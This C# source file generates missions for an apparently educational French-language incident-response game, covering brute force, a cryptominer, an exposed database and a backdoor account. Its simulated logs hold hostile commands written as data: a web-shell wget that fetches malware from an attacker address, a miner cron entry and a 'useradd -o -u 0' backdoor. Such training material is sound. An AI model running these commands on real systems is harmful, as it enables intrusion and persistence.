using System;
using System.Collections.Generic;
using System.Linq;

namespace PatchRoom.Missions
{
    /// <summary>
    /// Fabrique des missions au hasard quand les missions écrites à la main sont finies.
    /// 4 types d'attaques (force brute, cryptominer, service exposé, compte backdoor),
    /// avec des clients, IP, noms de fichiers et PID différents à chaque fois.
    /// Même numéro de mission = même mission (utile pour la sauvegarde).
    /// </summary>
    public static class MissionGenerator
    {
        class Client
        {
            public string first, company, domain, business, host;
            public Client(string first, string company, string domain, string business, string host)
            { this.first = first; this.company = company; this.domain = domain; this.business = business; this.host = host; }
        }

        static readonly Client[] Clients =
        {
            new Client("Amine", "Pharmacie Al Amal", "pharmacie-alamal.ma", "une pharmacie de quartier", "srv-pharma"),
            new Client("Salma", "École Les Orangers", "ecole-orangers.ma", "une école privée", "srv-ecole"),
            new Client("Hamza", "Garage Atlas Auto", "atlas-auto.ma", "un garage automobile", "srv-garage"),
            new Client("Imane", "Cabinet Dr Berrada", "cabinet-berrada.ma", "un cabinet médical", "srv-cabinet"),
            new Client("Omar", "Coopérative Safran Taliouine", "safran-taliouine.ma", "une coopérative agricole", "srv-coop"),
            new Client("Khadija", "Riad Dar Zitoun", "darzitoun.ma", "une maison d'hôtes", "srv-riad"),
            new Client("Yassine", "Startup PayLink", "paylink.ma", "une startup de paiement", "srv-paylink"),
            new Client("Leila", "Librairie Al Kalam", "alkalam-livres.ma", "une librairie en ligne", "srv-librairie"),
            new Client("Mehdi", "Transport Rapid Nord", "rapidnord.ma", "une société de transport", "srv-transport"),
            new Client("Nora", "Agence Immo Corniche", "immo-corniche.ma", "une agence immobilière", "srv-immo"),
        };

        static readonly string[] Users = { "sanae", "rachid", "youness", "meryem", "anas", "hajar", "ilyas", "zineb" };

        public static MissionData Generate(int index)
        {
            var rng = new Random(index * 7919 + 13);
            var c = Clients[rng.Next(Clients.Length)];
            string id = (index + 1).ToString("000");
            int kind = rng.Next(4);

            MissionData m;
            switch (kind)
            {
                case 0: m = BruteForce(rng, c, compareSources: (index / 4) % 2 == 1); break;
                case 1: m = Miner(rng, c); break;
                case 2: m = Exposed(rng, c); break;
                default: m = Backdoor(rng, c); break;
            }

            m.id = id;
            m.signature = c.first;
            m.reward = 600 + Math.Min(index, 20) * 25;          // les missions paient un peu plus avec le temps
            m.timeLimitMinutes = 14 + rng.Next(3) * 2;
            m.ticket.from = $"{c.first.ToLowerInvariant()}@{c.domain} ({c.company})";
            return m;
        }

        // ---------- Outils ----------

        static string PublicIp(Random r)
        {
            int[] firsts = { 45, 91, 103, 141, 176, 185, 193, 212 };
            return $"{firsts[r.Next(firsts.Length)]}.{r.Next(1, 254)}.{r.Next(1, 254)}.{r.Next(2, 254)}";
        }

        static string MoroccanIp(Random r)
        {
            int[] firsts = { 41, 105, 160, 196 };
            return $"{firsts[r.Next(firsts.Length)]}.{r.Next(1, 254)}.{r.Next(1, 254)}.{r.Next(2, 254)}";
        }

        static StepData Step(string title, string instruction, ConditionData done, string[] explanation, string[] hints, bool implied = false) =>
            new StepData { title = title, instruction = instruction, doneWhen = done, explanation = explanation, hints = hints, impliedByLater = implied };

        static ConditionData Cmd(string c) => new ConditionData { type = "commandRun", command = c };
        static ConditionData Obj(string o) => new ConditionData { type = "objective", objective = o };
        static ConditionData Grep(string f, params string[] words) => new ConditionData { type = "grepFound", file = f, mustContain = words };
        static ConditionData Read(string f) => new ConditionData { type = "fileRead", file = f };

        static QuizData Q(string q, string[] choices, int answer, string why) =>
            new QuizData { question = q, choices = choices, answer = answer, explanation = why };

        static FileData File(string name, params string[] lines) => new FileData { name = name, lines = lines };
        static UserData User(string name, string pwd) => new UserData { name = name, password = pwd };

        static string Stamp(Random r, int hour, ref int minute, ref int second)
        {
            second += 2 + r.Next(3);
            if (second >= 60) { second -= 60; minute++; }
            return $"Nov 26 {hour:00}:{minute:00}:{second:00}";
        }

        // ---------- 1. Force brute ----------

        static MissionData BruteForce(Random r, Client c, bool compareSources)
        {
            string user = Users[r.Next(Users.Length)];
            string weak = user + (2020 + r.Next(6));
            string attacker = PublicIp(r), office = MoroccanIp(r);
            string host = c.host;
            int hour = 1 + r.Next(4), min = r.Next(50), sec = 0;

            var log = new List<string>();
            int fails = 8 + r.Next(10);
            for (int i = 0; i < fails; i++)
                log.Add($"{Stamp(r, hour, ref min, ref sec)} {host} sshd[{3000 + i * 4}]: Failed password for {user} from {(compareSources ? office : attacker)} port {40000 + r.Next(20000)} ssh2");
            log.Add($"{Stamp(r, hour, ref min, ref sec)} {host} sshd[{3100}]: Accepted password for {user} from {attacker} port {40000 + r.Next(20000)} ssh2");
            log.Insert(0, $"Nov 25 18:{10 + r.Next(40):00}:{r.Next(60):00} {host} sshd[2101]: Accepted password for {user} from {office} port 51022 ssh2");
            log.Add($"Nov 26 09:{r.Next(60):00}:{r.Next(60):00} {host} sshd[4100]: Accepted password for {user} from {office} port 52310 ssh2");

            var data = new MissionData
            {
                title = $"Connexion suspecte chez {c.company}",
                ticket = new TicketData
                {
                    priority = "HAUTE",
                    subject = $"Quelqu'un utilise le compte de {Cap(user)} ?",
                    body = new[] { $"\"Bonjour, notre employé(e) {Cap(user)} a reçu une alerte de connexion à {hour}h du matin.",
                                   " Personne ne travaillait à cette heure-là. Notre serveur s'appelle " + host + ".",
                                   " Vous pouvez vérifier ce qui s'est passé ?\"" }
                },
                role = new[] { $"TON RÔLE : tu es connecté (root) au serveur {host} de {c.company} ({c.business}).",
                               $"TON BUT  : trouver qui est entré dans le compte de {user}, puis le protéger." },
                machine = new MachineData
                {
                    hostname = host,
                    users = new[] { User("root", "R00t#" + r.Next(10000, 99999) + "!xQ"), User(user, weak) },
                    files = new[] { File("auth.log", log.ToArray()), File("notes.txt", $"rappel : mot de passe {user} = {weak}  (à ne pas laisser ici !)") }
                },
                objectives = new[]
                {
                    new ObjectiveData { id = "pwd", label = $"mot de passe de {user} changé", type = "passwordChanged", user = user },
                    new ObjectiveData { id = "ip", label = "IP de l'attaquant bloquée", type = "ipBlocked", ip = attacker }
                },
                warnings = new[]
                {
                    new WarningData { when = "ipBlocked", value = office, message = new[] { $"Attention : {office} est l'adresse du BUREAU (connexion normale). Débloque-la :  ufw allow {office}" } }
                },
                steps = new[]
                {
                    Step("Voir les fichiers", "Tape  ls  pour voir les fichiers du serveur.", Cmd("ls"),
                        new[] { "[OK] auth.log est le journal des connexions. (Et notes.txt contient un mot de passe en clair... mauvaise idée !)" },
                        new[] { "Commence par regarder ce qu'il y a sur le serveur.", "La commande fait 2 lettres.", "Tape exactement :  ls" }),
                    Step("Chercher les échecs", "Cherche les tentatives ratées :  grep Failed auth.log", Grep("auth.log", "Failed"),
                        new[] { $"[OK] {fails} échecs en quelques secondes depuis {attacker} : c'est une attaque par FORCE BRUTE." },
                        new[] { "Dans auth.log, un mot de passe faux est noté 'Failed'.", "grep cherche un mot dans un fichier.", "Tape exactement :  grep Failed auth.log" }),
                    Step("Vérifier s'il est entré", "Cherche les connexions réussies :  grep Accepted auth.log", Grep("auth.log", "Accepted", attacker),
                        new[] { $"[OK] À {hour}h, {attacker} a réussi à entrer ! Les connexions depuis {office} sont normales (le bureau)." },
                        new[] { "Une connexion réussie est notée 'Accepted'.", "Même commande que l'étape d'avant, avec un autre mot.", "Tape exactement :  grep Accepted auth.log" }, true),
                    Step("Changer le mot de passe", $"Change le mot de passe :  passwd {user}", Obj("pwd"),
                        new[] { "[OK] L'attaquant ne peut plus utiliser l'ancien mot de passe." },
                        new[] { $"Le mot de passe '{weak}' était trop facile à deviner.", "La commande s'appelle passwd.", $"Tape  passwd {user}  puis un mot de passe fort, ex : Olive-Vent-73!" }),
                    Step("Bloquer l'attaquant", "Bloque l'adresse de la connexion suspecte.", Obj("ip"),
                        new[] { "[OK] L'adresse de l'attaquant est bloquée." },
                        new[] { "Reprends l'adresse repérée dans le journal.", "La commande est ufw deny, suivie de l'adresse.", $"Tape exactement :  ufw deny {attacker}" })
                },
                lesson = new[] { "FICHE DE COURS : FORCE BRUTE", "",
                    "1. Beaucoup de 'Failed password' en peu de temps = un programme qui devine les mots de passe.",
                    $"2. '{weak}' (prénom + année) fait partie des premiers essais des pirates.",
                    "3. Réparer : mot de passe fort + bloquer l'IP. Prévenir : MFA + fail2ban + pas de mot de passe en clair." },
                quiz = PickQuiz(r, BruteQuiz)
            };
            if (compareSources) AddAccessComparison(data, office, attacker);
            return data;
        }

        static void AddAccessComparison(MissionData data, string office, string attacker)
        {
            data.ticket.body[1] = " Notre équipe réseau a laissé son relevé des accès dans bureau.log.";
            data.machine.files = data.machine.files.Append(File("bureau.log",
                $"Adresse du bureau : {office}",
                "Intervention prévue cette nuit : certains essais de connexion du bureau ont échoué.",
                "Aucun accès externe n'a été autorisé.")).ToArray();
            data.steps[1] = Step("Vérifier les accès prévus", "Lis le relevé de l'équipe réseau.", Read("bureau.log"),
                new[] { "[OK] Les essais ratés du bureau correspondent à une intervention prévue." },
                new[] { "Le client mentionne un relevé dans son mail.", "Utilise cat pour lire le relevé.", "Tape exactement : cat bureau.log" });
            data.steps[2] = Step("Comparer les deux journaux", "Identifie la connexion réussie qui ne vient pas du bureau.",
                Grep("auth.log", "Accepted", attacker),
                new[] { "[OK] L'adresse externe a réussi à se connecter sans les échecs observés du côté du bureau." },
                new[] { "Compare les réussites de auth.log à l'adresse de bureau.log.", "Utilise grep pour filtrer sur Accepted.", "Tape exactement : grep Accepted auth.log" });
            data.lesson = new[]
            {
                "FICHE DE COURS : CONNEXION NON AUTORISÉE",
                "Les échecs ont une explication connue. La connexion externe réussie justifie la correction.",
                "Les journaux ne suffisent pas à établir comment le mot de passe a été obtenu."
            };
            data.debrief = new[]
            {
                "Incident : un accès externe a réussi pendant une intervention interne autorisée.",
                "Correction : le mot de passe a été remplacé et l'adresse externe bloquée.",
                "Vérification : contrôle le pare-feu et compare les nouvelles connexions au relevé du bureau."
            };
            data.quiz = new[]
            {
                Q("Quel élément a permis d'écarter les échecs du bureau ?",
                    new[] { "Le relevé de l'intervention", "Le nom du serveur", "Le nombre de lignes du journal" },
                    0, "Le relevé associe l'adresse du bureau à une intervention prévue."),
                Q("Quel événement prouve qu'un accès externe a réussi ?",
                    new[] { "Un échec interne", "Une connexion Accepted depuis une adresse externe", "Une mise à jour" },
                    1, "Accepted indique que la connexion a réussi."),
                Q("Comment vérifier la correction ?",
                    new[] { "Effacer le journal", "Fermer le terminal", "Contrôler la règle et surveiller les connexions" },
                    2, "La règle vérifie le blocage et les journaux montrent les connexions suivantes.")
            };
        }

        // ---------- 2. Cryptominer persistant ----------

        static MissionData Miner(Random r, Client c)
        {
            string[] names = { "kworkerd", "systemd-netd", "dbus-helper", "kthreadd2", "snapd-update", "cupsd-svc" };
            string name = names[r.Next(names.Length)];
            string folder = r.Next(2) == 0 ? "/tmp" : "/var/tmp";
            string path = $"{folder}/.{name}";
            string attacker = PublicIp(r), client = MoroccanIp(r);
            int pid = 4000 + r.Next(5000);
            string pool = $"pool.{(r.Next(2) == 0 ? "minexmr" : "hashvault")}.example:{(r.Next(2) == 0 ? 4444 : 3333)}";

            var cron = new List<string> { "0 3 * * *   /usr/bin/backup.sh", "*/30 * * * *   /usr/bin/check_disk.sh" };
            int cronPos = r.Next(cron.Count + 1);
            cron.Insert(cronPos, $"* * * * *   {path} -o {pool} >/dev/null 2>&1");
            int cronNumber = cronPos + 1;

            return new MissionData
            {
                title = $"Serveur très lent chez {c.company}",
                ticket = new TicketData
                {
                    priority = "HAUTE",
                    subject = "Notre serveur rame depuis hier !",
                    body = new[] { "\"Bonjour, depuis hier notre serveur est extrêmement lent.",
                                   " Le ventilateur tourne à fond et notre site met une minute à s'afficher.",
                                   $" Le serveur s'appelle {c.host}. Vous pouvez regarder ?\"" }
                },
                role = new[] { $"TON RÔLE : tu es connecté (root) au serveur {c.host} de {c.company}.",
                               "TON BUT  : trouver ce qui mange le processeur et le supprimer POUR DE BON." },
                machine = new MachineData
                {
                    hostname = c.host,
                    users = new[] { User("root", "Rt#" + r.Next(10000, 99999) + "!kZ") },
                    files = new[]
                    {
                        File(path, "\u007fELF (fichier binaire illisible)", "...xmrig...", $"...{pool}..."),
                        File("/usr/bin/backup.sh", "#!/bin/bash", "tar czf /backup/site.tgz /var/www"),
                        File("/usr/bin/check_disk.sh", "#!/bin/bash", "df -h > /var/log/disk.txt"),
                        File("/var/www/index.html", $"<h1>{c.company}</h1>"),
                        File("access.log",
                            $"25/Nov 10:02:11 {client} \"GET / HTTP/1.1\" 200",
                            $"25/Nov 22:41:03 {attacker} \"GET /admin/plugins.php HTTP/1.1\" 200",
                            $"25/Nov 22:41:19 {attacker} \"POST /admin/plugins.php (plugin: backdoor.php) HTTP/1.1\" 200",
                            $"25/Nov 22:41:40 {attacker} \"GET /plugins/backdoor.php?cmd=wget http://{attacker}/{name} -O {path} HTTP/1.1\" 200",
                            $"25/Nov 22:41:52 {attacker} \"GET /plugins/backdoor.php?cmd=crontab (ajout {name}) HTTP/1.1\" 200",
                            $"26/Nov 09:15:30 {client} \"GET / HTTP/1.1\" 504 (trop lent)")
                    },
                    processes = new[]
                    {
                        new ProcessData { pid = 1, user = "root", cpu = 0.1f, command = "/sbin/init", essential = true },
                        new ProcessData { pid = 300 + r.Next(100), user = "root", cpu = 0.2f, command = "sshd", essential = true },
                        new ProcessData { pid = 420, user = "root", cpu = 0.0f, command = "cron", essential = true },
                        new ProcessData { pid = 800 + r.Next(100), user = "www-data", cpu = 1.1f, command = "nginx: worker process", essential = true },
                        new ProcessData { pid = pid, user = "www-data", cpu = 92f + r.Next(70) / 10f, command = $"{path} -o {pool}", respawnCron = name, respawnFile = path }
                    },
                    cron = cron.ToArray()
                },
                objectives = new[]
                {
                    new ObjectiveData { id = "miner", label = "malware arrêté", type = "processKilled", process = name },
                    new ObjectiveData { id = "cron", label = "relance auto supprimée", type = "cronRemoved", contains = name },
                    new ObjectiveData { id = "file", label = "fichier supprimé", type = "fileDeleted", file = path },
                    new ObjectiveData { id = "ip", label = "serveur du pirate bloqué", type = "ipBlocked", ip = attacker }
                },
                warnings = new[]
                {
                    new WarningData { when = "processKilled", value = "nginx", message = new[] { "ATTENTION : nginx, c'est le SITE WEB du client ! Ne tue que le programme suspect." } },
                    new WarningData { when = "processKilled", value = "sshd", message = new[] { "ATTENTION : sshd, c'est ta propre connexion au serveur !" } }
                },
                steps = new[]
                {
                    Step("Voir les programmes", "Tape  top  pour voir les programmes, du plus gourmand au moins gourmand.", Cmd("ps"),
                        new[] { $"[OK] {path} utilise presque tout le processeur ! Fichier caché (point) dans {folder} : c'est un CRYPTOMINER." },
                        new[] { "Une commande liste les programmes en cours, triés par processeur.", "Elle a 3 lettres et commence par t.", "Tape exactement :  top" }),
                    Step("Arrêter le malware", $"Arrête-le avec son PID :  kill {pid}", Obj("miner"),
                        new[] { "[OK] Arrêté... pour l'instant. Méfie-toi, il peut revenir." },
                        new[] { "kill arrête un programme grâce à son PID (visible dans top).", $"Le PID du programme suspect est {pid}.", $"Tape exactement :  kill {pid}" }, true),
                    Step("Trouver ce qui le relance", "Regarde les tâches planifiées :  crontab -l", Cmd("crontab"),
                        new[] { $"[OK] La tâche n°{cronNumber} ('* * * * *' = chaque minute) relance le malware : c'est la PERSISTANCE." },
                        new[] { "Les tâches automatiques de Linux s'appellent cron.", "crontab avec l'option -l les affiche.", "Tape exactement :  crontab -l" }, true),
                    Step("Supprimer la tâche", $"Supprime la tâche pirate (la n°{cronNumber}) :  crontab -d {cronNumber}", Obj("cron"),
                        new[] { "[OK] Plus de relance automatique. (Les autres tâches sont normales : on les garde.)" },
                        new[] { $"Seule la tâche qui lance {name} est pirate.", $"C'est la n°{cronNumber} dans la liste.", $"Tape exactement :  crontab -d {cronNumber}" }),
                    Step("Supprimer le fichier", $"Supprime le malware :  rm {path}", Obj("file"),
                        new[] { "[OK] Le fichier du malware est supprimé." },
                        new[] { "Le programme est un fichier caché.", "rm supprime un fichier.", $"Tape exactement :  rm {path}" }),
                    Step("Comprendre l'entrée", $"Cherche comment il est arrivé :  grep {name} access.log", Grep("access.log", "wget"),
                        new[] { $"[OK] {attacker} a installé un faux plugin (backdoor.php) dans l'admin du site, puis a téléchargé le malware." },
                        new[] { "access.log garde toutes les visites du site.", "Cherche le nom du malware dans ce journal.", $"Tape exactement :  grep {name} access.log" }, true),
                    Step("Bloquer le pirate", $"Bloque son serveur :  ufw deny {attacker}", Obj("ip"),
                        new[] { "[OK] Le serveur du pirate est bloqué." },
                        new[] { "Le pare-feu s'appelle ufw.", $"L'IP du pirate est {attacker}.", $"Tape exactement :  ufw deny {attacker}" })
                },
                lesson = new[] { "FICHE DE COURS : CRYPTOMINER", "",
                    "1. Serveur lent + programme inconnu à ~100 % CPU = suspect (top).",
                    "2. Un malware sérieux a une PERSISTANCE (ici cron) : kill seul ne suffit pas.",
                    "3. Nettoyer : la tâche, le fichier, puis bloquer le pirate. Corriger la cause : l'admin du site mal protégée." },
                quiz = PickQuiz(r, MinerQuiz)
            };
        }

        // ---------- 3. Service exposé + secret lisible ----------

        static MissionData Exposed(Random r, Client c)
        {
            var services = new[]
            {
                (port: 3306, svc: "mysql (base)", name: "MySQL", log: "mysql.log", deny: "Access denied for user 'root'@'{0}'", ok: "Connect OK : user 'app'@'{0}'"),
                (port: 6379, svc: "redis (cache)", name: "Redis", log: "redis.log", deny: "AUTH failed from {0}", ok: "Client {0} : CONFIG GET * (OK)"),
                (port: 27017, svc: "mongodb (base)", name: "MongoDB", log: "mongod.log", deny: "Authentication failed for app from {0}", ok: "Connection accepted from {0} : find(clients)"),
                (port: 9200, svc: "elasticsearch", name: "Elasticsearch", log: "elastic.log", deny: "unauthorized request from {0}", ok: "GET /clients/_search from {0} (200)")
            };
            var s = services[r.Next(services.Length)];
            string secret = r.Next(2) == 0 ? ".env" : "config.yml";
            string attacker = PublicIp(r);
            string pwd = c.host.Replace("srv-", "") + (100 + r.Next(900));

            var log = new List<string>();
            for (int i = 0; i < 4; i++) log.Add($"26/Nov 0{1 + i / 2}:{10 + i:00}:0{i} " + string.Format(s.deny, attacker));
            log.Add($"26/Nov 02:20:41 " + string.Format(s.ok, attacker));
            log.Add($"26/Nov 09:00:01 " + string.Format(s.ok, "127.0.0.1") + " (le site web, normal)");

            return new MissionData
            {
                title = $"Données exposées chez {c.company}",
                ticket = new TicketData
                {
                    priority = "CRITIQUE",
                    subject = "Un inconnu dit avoir nos données !",
                    body = new[] { $"\"Bonjour, un inconnu nous a écrit : 'Votre {s.name} est ouvert, j'ai copié vos clients.'",
                                   " On ne sait pas si c'est vrai, mais on a peur.",
                                   $" Notre serveur s'appelle {c.host}. Aidez-nous !\"" }
                },
                role = new[] { $"TON RÔLE : tu es connecté (root) au serveur {c.host} de {c.company}.",
                               "TON BUT  : trouver la porte ouverte, la fermer, et protéger les secrets qui ont fuité." },
                machine = new MachineData
                {
                    hostname = c.host,
                    users = new[] { User("root", "Rt#" + r.Next(10000, 99999) + "!vM"), User("app", pwd) },
                    files = new[]
                    {
                        File(secret, "# configuration du site", $"DB_PORT={s.port}", "DB_USER=app", $"DB_PASSWORD={pwd}"),
                        File(s.log, log.ToArray()),
                        File("index.php", $"<?php // site de {c.company}")
                    },
                    permissions = new[] { new FilePermData { file = secret, mode = "644", owner = "www-data" } },
                    processes = new[]
                    {
                        new ProcessData { pid = 1, user = "root", cpu = 0.1f, command = "/sbin/init", essential = true },
                        new ProcessData { pid = 310 + r.Next(80), user = "root", cpu = 0.2f, command = "sshd", essential = true },
                        new ProcessData { pid = 700 + r.Next(80), user = "www-data", cpu = 1.2f, command = "nginx: worker process", essential = true },
                        new ProcessData { pid = 900 + r.Next(80), user = s.name.ToLowerInvariant(), cpu = 2.5f, command = s.svc.Split(' ')[0] + " --bind 0.0.0.0", essential = true }
                    },
                    ports = new[]
                    {
                        new PortData { port = 22, service = "ssh", address = "0.0.0.0" },
                        new PortData { port = 80, service = "nginx (site web)", address = "0.0.0.0" },
                        new PortData { port = 443, service = "nginx (https)", address = "0.0.0.0" },
                        new PortData { port = s.port, service = s.svc, address = "0.0.0.0" }
                    }
                },
                objectives = new[]
                {
                    new ObjectiveData { id = "port", label = $"port {s.port} fermé", type = "portBlocked", port = s.port },
                    new ObjectiveData { id = "secret", label = $"{secret} protégé (600)", type = "fileMode", file = secret, mode = "600" },
                    new ObjectiveData { id = "pwd", label = "mot de passe 'app' changé", type = "passwordChanged", user = "app" }
                },
                warnings = new[]
                {
                    new WarningData { when = "portBlocked", value = "80", message = new[] { "ATTENTION : le port 80, c'est le SITE WEB ! Rouvre-le :  ufw allow 80" } },
                    new WarningData { when = "portBlocked", value = "443", message = new[] { "ATTENTION : le port 443, c'est le site en HTTPS ! Rouvre-le :  ufw allow 443" } },
                    new WarningData { when = "portBlocked", value = "22", message = new[] { "ATTENTION : le port 22, c'est SSH, ta propre connexion ! Rouvre-le :  ufw allow 22" } }
                },
                steps = new[]
                {
                    Step("Voir les portes ouvertes", "Affiche les ports ouverts :  netstat", Cmd("netstat"),
                        new[] { $"[OK] Le port {s.port} ({s.name}) est ouvert à TOUT Internet. Il ne devrait parler qu'au serveur lui-même." },
                        new[] { "Chaque service écoute sur un PORT numéroté.", "La commande netstat liste les ports.", "Tape exactement :  netstat" }),
                    Step("Vérifier l'attaque", $"Regarde le journal :  grep {attacker} {s.log}", Grep(s.log, attacker),
                        new[] { $"[OK] C'est vrai : {attacker} a essayé, puis a réussi à accéder aux données." },
                        new[] { $"{s.log} garde les connexions au service.", "Cherche l'IP qui n'est pas 127.0.0.1.", $"Tape :  grep {attacker} {s.log}" }),
                    Step("Fermer la porte", $"Ferme le port à Internet :  ufw deny {s.port}", Obj("port"),
                        new[] { $"[OK] Le port {s.port} est fermé pour Internet." },
                        new[] { "ufw peut bloquer un PORT, pas seulement une IP.", $"Le port de {s.name} est {s.port}.", $"Tape exactement :  ufw deny {s.port}" }),
                    Step("Regarder les droits", "Affiche les fichiers avec leurs droits :  ls -l", Cmd("ls"),
                        new[] { $"[OK] {secret} est en 644 : tout le monde peut le lire. Il contient le mot de passe en clair !" },
                        new[] { "ls a une option pour afficher les détails.", "L'option est -l (comme 'long').", "Tape exactement :  ls -l" }, true),
                    Step("Protéger le secret", $"Rends-le privé :  chmod 600 {secret}", Obj("secret"),
                        new[] { $"[OK] {secret} est maintenant en 600 (-rw-------)." },
                        new[] { "chmod change les droits.", "600 = seul le propriétaire lit et écrit.", $"Tape exactement :  chmod 600 {secret}" }),
                    Step("Changer le mot de passe fuité", "Change le mot de passe volé :  passwd app", Obj("pwd"),
                        new[] { "[OK] Le mot de passe volé ne marche plus." },
                        new[] { "Un mot de passe qui a fuité se change TOUJOURS.", "Le compte s'appelle app.", "Tape  passwd app  puis un mot de passe fort, ex : Cedre-Lune-19!" })
                },
                lesson = new[] { "FICHE DE COURS : SERVICE EXPOSÉ", "",
                    $"1. Une base ou un cache ({s.name}, port {s.port}) ne doit jamais être ouvert à Internet.",
                    "2. On ferme la PORTE (ufw deny <port>), pas seulement l'IP du pirate.",
                    "3. Les fichiers de secrets en 600, et tout mot de passe qui a fuité est changé." },
                quiz = PickQuiz(r, ExposedQuiz)
            };
        }

        // ---------- 4. Compte backdoor ----------

        static MissionData Backdoor(Random r, Client c)
        {
            string[] backdoors = { "support2", "sysadm", "backup_svc", "maint", "helpdesk1", "nagios2" };
            string bd = backdoors[r.Next(backdoors.Length)];
            string victim = r.Next(2) == 0 ? "admin" : "deploy";
            string weak = victim + (r.Next(2) == 0 ? "123" : "2024");
            string owner = Users[r.Next(Users.Length)];
            string attacker = PublicIp(r), ownerIp = MoroccanIp(r);
            int hour = 2 + r.Next(3);

            return new MissionData
            {
                title = $"Compte inconnu chez {c.company}",
                ticket = new TicketData
                {
                    priority = "HAUTE",
                    subject = $"Un compte '{bd}' que personne ne connaît",
                    body = new[] { $"\"Bonjour, on a découvert un compte '{bd}' sur notre serveur {c.host}.",
                                   " Personne chez nous ne l'a créé, et notre prestataire non plus.",
                                   " Pouvez-vous vérifier ?\"" }
                },
                role = new[] { $"TON RÔLE : tu es connecté (root) au serveur {c.host} de {c.company}.",
                               "TON BUT  : comprendre qui a créé ce compte, couper l'accès du pirate et fermer la porte utilisée." },
                machine = new MachineData
                {
                    hostname = c.host,
                    users = new[] { User("root", "Rt#" + r.Next(10000, 99999) + "!pW"), User(owner, Cap(owner) + "-Jardin-" + r.Next(10, 99) + "!"), User(victim, weak), User(bd, "P4ss!" + bd) },
                    files = new[]
                    {
                        File("/etc/passwd",
                            "# compte:x:UID:GID:description:dossier:shell     (UID 0 = pouvoirs de root !)",
                            "root:x:0:0:root:/root:/bin/bash",
                            $"{owner}:x:1000:1000:{Cap(owner)}:/home/{owner}:/bin/bash",
                            $"{victim}:x:1001:1001:compte technique:/home/{victim}:/bin/bash",
                            "www-data:x:33:33:site web:/var/www:/usr/sbin/nologin",
                            $"{bd}:x:0:0::/home/{bd}:/bin/bash"),
                        File("auth.log",
                            $"Nov 26 0{hour}:05:12 {c.host} sshd[3301]: Failed password for {victim} from {attacker} port 40112 ssh2",
                            $"Nov 26 0{hour}:05:16 {c.host} sshd[3305]: Failed password for {victim} from {attacker} port 40118 ssh2",
                            $"Nov 26 0{hour}:05:20 {c.host} sshd[3309]: Accepted password for {victim} from {attacker} port 40125 ssh2",
                            $"Nov 26 0{hour}:06:40 {c.host} sudo: {victim} : COMMAND=/usr/sbin/useradd -o -u 0 {bd}",
                            $"Nov 26 0{hour}:06:41 {c.host} useradd[3350]: new user: name={bd}, UID=0, GID=0",
                            $"Nov 26 0{hour}:09:02 {c.host} sshd[3390]: Accepted password for {bd} from {attacker} port 40201 ssh2",
                            $"Nov 26 09:01:10 {c.host} sshd[4012]: Accepted password for {owner} from {ownerIp} port 51233 ssh2")
                    },
                    processes = new[]
                    {
                        new ProcessData { pid = 1, user = "root", cpu = 0.1f, command = "/sbin/init", essential = true },
                        new ProcessData { pid = 500 + r.Next(80), user = "root", cpu = 0.2f, command = "sshd", essential = true }
                    },
                    logins = new[]
                    {
                        $"{owner,-12} {ownerIp,-18} Thu Nov 26 09:01   encore connecté(e)",
                        $"{bd,-12} {attacker,-18} Thu Nov 26 0{hour}:09 - 0{hour}:40",
                        $"{victim,-12} {attacker,-18} Thu Nov 26 0{hour}:05 - 0{hour}:07",
                        $"{owner,-12} {ownerIp,-18} Wed Nov 25 18:22 - 19:05"
                    }
                },
                objectives = new[]
                {
                    new ObjectiveData { id = "backdoor", label = $"compte {bd} supprimé", type = "userDeleted", user = bd },
                    new ObjectiveData { id = "victim", label = $"mot de passe '{victim}' changé", type = "passwordChanged", user = victim },
                    new ObjectiveData { id = "ip", label = "IP du pirate bloquée", type = "ipBlocked", ip = attacker }
                },
                warnings = new[]
                {
                    new WarningData { when = "userDeleted", value = owner, message = new[] { $"Oups ! {owner} est un vrai employé du client. Vérifie toujours avant de supprimer un compte." } },
                    new WarningData { when = "ipBlocked", value = ownerIp, message = new[] { $"Attention : {ownerIp} est une connexion normale ({owner}, à 9h). Débloque-la :  ufw allow {ownerIp}" } }
                },
                steps = new[]
                {
                    Step("Qui s'est connecté ?", "Affiche l'historique des connexions :  last", Cmd("last"),
                        new[] { $"[OK] En pleine nuit, {attacker} s'est connecté avec '{victim}', puis avec '{bd}'." },
                        new[] { "Linux garde l'historique des connexions.", "La commande a 4 lettres : le contraire de 'first'.", "Tape exactement :  last" }),
                    Step("Lire le journal", $"Cherche comment {bd} a été créé :  grep {bd} auth.log", Grep("auth.log", "useradd"),
                        new[] { $"[OK] Le pirate a deviné '{weak}', puis créé {bd} avec UID=0 : c'est une BACKDOOR." },
                        new[] { "auth.log note aussi les créations de comptes.", "Cherche le nom du compte suspect.", $"Tape exactement :  grep {bd} auth.log" }),
                    Step("Voir les comptes", "Lis la liste des comptes :  cat /etc/passwd", Read("/etc/passwd"),
                        new[] { $"[OK] 3e champ = UID. root a 0... et {bd} aussi ! UID 0 = tous les pouvoirs." },
                        new[] { "La liste des comptes est dans /etc/passwd.", "Utilise cat pour l'afficher.", "Tape exactement :  cat /etc/passwd" }, true),
                    Step("Supprimer la backdoor", $"Supprime le compte du pirate :  userdel {bd}", Obj("backdoor"),
                        new[] { "[OK] Le compte fantôme est supprimé." },
                        new[] { "La commande pour supprimer un compte : userdel.", $"Le compte pirate est {bd}.", $"Tape exactement :  userdel {bd}" }),
                    Step("Changer le mot de passe", $"Change le mot de passe deviné :  passwd {victim}", Obj("victim"),
                        new[] { $"[OK] Le pirate ne peut plus utiliser '{victim}'." },
                        new[] { $"Le pirate est entré par {victim}.", "Change son mot de passe avec passwd.", $"Tape  passwd {victim}  puis un mot de passe fort, ex : Menthe-Pluie-27!" }),
                    Step("Bloquer le pirate", $"Bloque son adresse :  ufw deny {attacker}", Obj("ip"),
                        new[] { "[OK] L'IP du pirate est bloquée." },
                        new[] { "Le pare-feu s'appelle ufw.", $"L'IP des connexions de nuit est {attacker}.", $"Tape exactement :  ufw deny {attacker}" })
                },
                lesson = new[] { "FICHE DE COURS : BACKDOOR", "",
                    "1. last et auth.log racontent qui est entré, quand et comment.",
                    "2. Un compte avec UID 0 (autre que root) = porte dérobée du pirate.",
                    $"3. Nettoyer : supprimer la backdoor, changer '{weak}', bloquer l'IP, activer la MFA." },
                quiz = PickQuiz(r, BackdoorQuiz)
            };
        }

        // ---------- Banques de questions ----------

        static readonly QuizData[] BruteQuiz =
        {
            Q("Des dizaines de 'Failed password' en 1 minute depuis la même IP, c'est :", new[] { "une attaque par force brute", "une mise à jour", "une panne de courant" }, 0, "Un programme essaie des mots de passe à toute vitesse."),
            Q("Quel mot de passe résiste le mieux ?", new[] { "prenom2024", "Azerty123", "Olive-Vent-73!" }, 2, "Long, varié, sans info personnelle."),
